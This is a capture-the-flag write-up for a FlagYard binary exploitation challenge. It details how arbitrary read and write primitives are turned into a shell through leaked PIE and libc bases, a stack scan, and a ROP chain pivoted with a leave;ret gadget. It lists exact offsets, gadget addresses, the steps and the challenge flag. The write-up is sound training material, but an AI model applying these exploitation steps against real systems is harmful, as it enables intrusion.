# 3W — Write-What-Where

## Category

PWN (FlagYard, medium) — `tcp.flagyard.com:25192`

## Summary

The service hands you a clean arbitrary read and an arbitrary write, plus a free
PIE leak. Everything you'd normally do with that is closed off: Full RELRO makes
the GOT read-only, the `win`/`shell_backdoor`/`admin_console` functions are
decoys, and — the part that quietly wastes the most time — **`main` never
returns**, so there is no saved return address in `main`'s frame to hijack.

The way through is to notice that `write_qword` *does* return, and that its own
saved RIP is at a fixed, writable stack address. The write primitive can target
its own return address. Because `main`'s frame stays put across loop iterations,
you stage a ROP chain in the dead space above `main`'s frame first, then flip
`write_qword`'s saved RIP to a `leave; ret` gadget, which pivots `rsp` onto the
staged chain on the way out. `system("/bin/sh")`.

The offset from `environ` to the frame isn't brute-forced — it's *found*, by
scanning the stack for a value we already know (`read_qword`'s return address).

Flag: `FlagY{48df23570757811bb33e8e02ef26c736}`

---

## How I actually worked it

### 1. Read the binary before trusting the brief

The challenge notes I was handed came with a worked strategy and a list of libc
offsets. Both turned out to be wrong, and both would have failed silently, so
the first move was to re-derive everything from the files.

`objdump -d` on `main` gave the whole game away in two instructions:

```
21d9:  lea  rax,[rip+0x1114]   # "Goodbye!"
21e0:  call 10d0 <puts@plt>
21e8:  mov  edi,0x0
21ed:  call 1140 <exit@plt>    # option 3 -> exit(0), does NOT return
...
2202:  jmp  21a4 <main+0x34>   # loop back forever
```

**`main` has no `ret`.** Option 3 calls `exit(0)`; every other path jumps back to
the top of the loop. So the plan in the brief — write a ROP chain over `main`'s
return address, then send `3` to "return and hit the ROP chain" — cannot fire at
*any* offset. That explains the failed brute force over `0x50`–`0x480` and
`0x100`–`0x400`: those runs weren't missing the offset, they were writing to a
return address that is never popped.

This is the main lesson of the challenge. Before brute-forcing an unknown, check
that the thing you're aiming at will ever be *used*.

### 2. Re-derive the libc offsets

```
GNU C Library (Ubuntu GLIBC 2.39-0ubuntu8.7) stable release version 2.39.
```

| symbol / gadget | brief said | actually |
|---|---|---|
| `puts` | `0x87be0` | `0x87be0` ✓ |
| `system` | `0x58750` | `0x58750` ✓ |
| `environ` | `0x20ad58` | `0x20ad58` ✓ |
| `/bin/sh` | `0x1d8698` | **`0x1cb42f`** ✗ |
| `pop rdi; ret` | `0x2afcc` | **`0x10f78b`** ✗ |

Two of five were wrong. Even with a working trigger, that chain would have
jumped into garbage — which is likely part of why intermediate attempts looked
like "the offset is wrong" when the gadget addresses were also wrong. When two
unknowns can each produce the same symptom, pin down the ones you can *verify*
first.

Also grabbed `leave; ret` at `0x299d2` and a bare `ret` at `0x2882f`.

### 3. Find something that actually returns

If `main` never returns, what does? The two primitive functions:

```
write_qword:
    20b2:  endbr64
    20b6:  push rbp
    20b7:  mov  rbp,rsp
    ...
    2100:  mov  QWORD PTR [rax],rdx   <-- the arbitrary write
    210d:  call puts@plt              <-- "Done"
    2113:  leave
    2114:  ret                        <-- this one returns
```

`write_qword` performs the write and *then* executes `leave; ret`. So the write
can target `write_qword`'s own saved RIP, and the very same call's epilogue will
pop it. No extra trigger needed, no option 3, no `exit`.

Mapping the frame from `main`'s prologue (`push rbp; mov rbp,rsp; sub rsp,0x10`)
and the `call write_qword` at `21d2`:

```
  higher addresses
  main_rbp+0x08   main's saved RIP        <- loop never touches this or above
  main_rbp+0x00   main's saved RBP
  main_rbp-0x04   main's menu choice      <- REWRITTEN every iteration
  main_rbp-0x10   (main local, unused)
  main_rbp-0x18   write_qword saved RIP   == pie+0x21d7
  main_rbp-0x20   write_qword saved RBP   == main_rbp
  lower addresses
```

Two constraints fall out of that map:

- **Where the chain can't go.** The obvious spot is right after the saved RIP
  (`main_rbp-0x10`, `main_rbp-0x08`), but `main_rbp-0x04` holds the menu choice,
  rewritten by `mov DWORD PTR [rbp-0x4],eax` on *every* iteration. Any chain word
  overlapping it gets its high dword smashed before it can be used.
- **Ordering.** The pivot write must be last, because it fires immediately.

So the chain goes **above** `main`'s frame, at `main_rbp+0x08` and up — `main`'s
own saved RBP/RIP region, which the loop never writes because the loop never
returns. The thing that makes this challenge annoying (the infinite loop) is the
same thing that makes that region safe scratch space.

### 4. Pivot with `leave; ret`

Staging the chain high means `rsp` has to get there. Trace it:

```
write_qword's own epilogue:
  leave     -> rsp = rbp = main_rbp-0x20 ; pop rbp -> rbp = main_rbp
                                                      (its saved RBP *is* main's)
  ret       -> pops [main_rbp-0x18] = our gadget ; rsp = main_rbp-0x10

leave; ret gadget:
  leave     -> rsp = rbp = main_rbp ; pop rbp ; rsp = main_rbp+0x08
  ret       -> pops [main_rbp+0x08] = pop rdi ; rsp = main_rbp+0x10
```

The gadget works precisely because `write_qword`'s `leave` already restored
`rbp = main_rbp` for us. A second `leave` converts that into `rsp`. That's the
whole pivot — one gadget, no stack-lifting arithmetic.

Final layout:

```
main_rbp+0x08   pop rdi; ret
main_rbp+0x10   "/bin/sh"
main_rbp+0x18   ret              <- alignment, see below
main_rbp+0x20   system
```

**Why the bare `ret`.** After `main`'s prologue `main_rbp` is 16-byte aligned, so
landing on `system` with `rsp = main_rbp+0x20` means `rsp % 16 == 0` at function
entry. A real `call` leaves `rsp % 16 == 8`. glibc's `do_system` uses `movaps`
against the stack and faults on the misalignment. Inserting one `ret` shifts
everything by 8 and fixes it. This is the classic silent-crash-after-everything-
looks-right failure, and it's cheap insurance.

### 5. Don't brute-force the stack offset — search for a value you know

The brief's unsolved problem was "offset from `environ` to the target, unknown,
needs brute force." But with an arbitrary *read*, guessing is unnecessary.

`read_qword` is called from `main` at `21cb`, so while we're inside it the stack
at `main_rbp-0x18` holds exactly `pie_base + 0x21d0`. We already know
`pie_base` from the free `Reference: %p` leak. So:

1. Read `environ` to get any nearby stack address.
2. Walk **downward** from it, reading qwords, until one equals `pie_base+0x21d0`.
3. That address *is* `main_rbp-0x18`; therefore `main_rbp = addr + 0x18`.

Stale copies of that value from earlier frames live at *lower* addresses, so
scanning downward means the first hit is the live one. The result is exact, it
self-validates (a wrong guess simply never matches), and it's immune to the
environment-size differences between local and remote that make `environ`-relative
offsets unreliable in the first place. Remote landed on the correct frame on the
first attempt.

The scan is batched — 64 read requests pushed at once, then all 64 responses
parsed — so ~256 reads cost a handful of round trips instead of 256.

A sync detail worth recording: `setup()` calls `setbuf(stdin, NULL)`, so stdin is
**unbuffered**. That makes pipelining safe (the program can't read ahead and
swallow the shell commands queued behind the pivot), but it also means
`sendlineafter`-style prompt-following desyncs once you batch — the `> ` prompt
for request *n+1* is already sitting in your receive buffer. First local run hung
on exactly this. Fix: after the leak phase, send raw and count responses instead
of waiting on prompts.

### 6. What the decoys were for

Worth naming explicitly, since they're designed to absorb time:

- `win()` @ `0x1f88` — prints `Nothing Here!!!` and exits. Its address is leaked
  in the banner, which makes it *look* like the target. It's only there as the
  PIE leak.
- `shell_backdoor()` @ `0x12a7` — checks `rand() == 0x13371337` with a fixed seed
  `0xdeadbeef`, which is solvable, and then just prints `backdoor`.
- `admin_console()` @ `0x12d6` — same shape.
- `call_all_decoys()` @ `0x1e38` and the wall of `"... ok"` strings in `.rodata`
  exist to pad the binary so these look load-bearing.

The hint — *"can you turn that power into a shell?"* — is a nudge away from all of
them: the intended answer is libc, not anything in the binary.

---

## Steps

1. **PIE base** — parse `Service ready. Reference: 0x...` → `pie = ref - 0x1f88`.
2. **libc base** — read `[pie + 0x5f90]` (`puts@GOT`; Full RELRO makes the GOT
   read-only, not unreadable) → `libc = puts - 0x87be0`.
3. **Stack foothold** — read `[libc + 0x20ad58]` (`environ`).
4. **Locate the frame** — scan down from `environ` for `pie + 0x21d0`
   (`read_qword`'s return address) → `main_rbp = hit + 0x18`.
5. **Stage the chain** above `main`'s frame:
   `main_rbp+0x08 = pop rdi`, `+0x10 = "/bin/sh"`, `+0x18 = ret`, `+0x20 = system`.
6. **Pivot** — write `leave; ret` to `main_rbp-0x18` (`write_qword`'s own saved
   RIP). Its epilogue pops the gadget, the gadget moves `rsp` to `main_rbp+0x08`,
   the chain runs.
7. `cat flag`.

## Reproduce

```bash
cd FLAG_YARD/PWN
python3 solve_3w.py           # remote: tcp.flagyard.com:25192
python3 solve_3w.py local     # against ./chall with the shipped ld/libc
```

Output on the live instance:

```
[+] PIE base:  0x55bb69c1c000
[+] libc base: 0x7fd3da200000
[+] environ:   0x7ffe4d7c86e8
[+] main rbp:  0x7ffe4d7c85b0  (saved RIP slot 0x7ffe4d7c8598)
[*] pivoting...
FlagY{48df23570757811bb33e8e02ef26c736}
```

Verified twice: local shell against the provided `libc.so.6` (prints the fake
`FlagY{fake_flag_for_players}`), and the remote instance (real flag, plus `ls`
showing `flag  ld-linux-x86-64.so.2  libc.so.6  run`).

## Offsets

| | offset | note |
|---|---|---|
| `win` | `pie+0x1f88` | banner leak only; decoy |
| `read_qword` ret site | `pie+0x21d0` | the scan needle |
| `write_qword` ret site | `pie+0x21d7` | lives at `main_rbp-0x18` |
| `puts@GOT` | `pie+0x5f90` | readable under Full RELRO |
| `puts` | `libc+0x87be0` | |
| `system` | `libc+0x58750` | |
| `environ` | `libc+0x20ad58` | |
| `/bin/sh` | `libc+0x1cb42f` | brief had `0x1d8698` — wrong |
| `pop rdi; ret` | `libc+0x10f78b` | brief had `0x2afcc` — wrong |
| `leave; ret` | `libc+0x299d2` | the pivot |
| `ret` | `libc+0x2882f` | 16-byte realignment |

## Takeaways

- **Check the trigger exists before tuning the payload.** An infinite loop with
  `exit()` means no `ret` in `main`, and no amount of offset search fixes that.
- **An arbitrary read replaces brute force.** If you can read the stack, scan for
  a value you can predict rather than guessing a distance. It's exact, it
  self-validates, and it survives local↔remote environment differences.
- **The primitive's own frame is a target.** A write helper that ends in
  `leave; ret` can overwrite its own saved RIP, giving you a trigger with no
  separate exit path.
- **`leave; ret` is the natural pivot here** because the callee's epilogue has
  already loaded `rbp` with the frame you want to pivot onto.
- **Verify supplied offsets.** Two of the five in the brief were wrong; they fail
  identically to a wrong stack offset, which makes the bug hard to localise.
- **Mind stack alignment into `system`** — add a `ret` when `rsp % 16 == 0`.

## Flag

```
FlagY{48df23570757811bb33e8e02ef26c736}
```
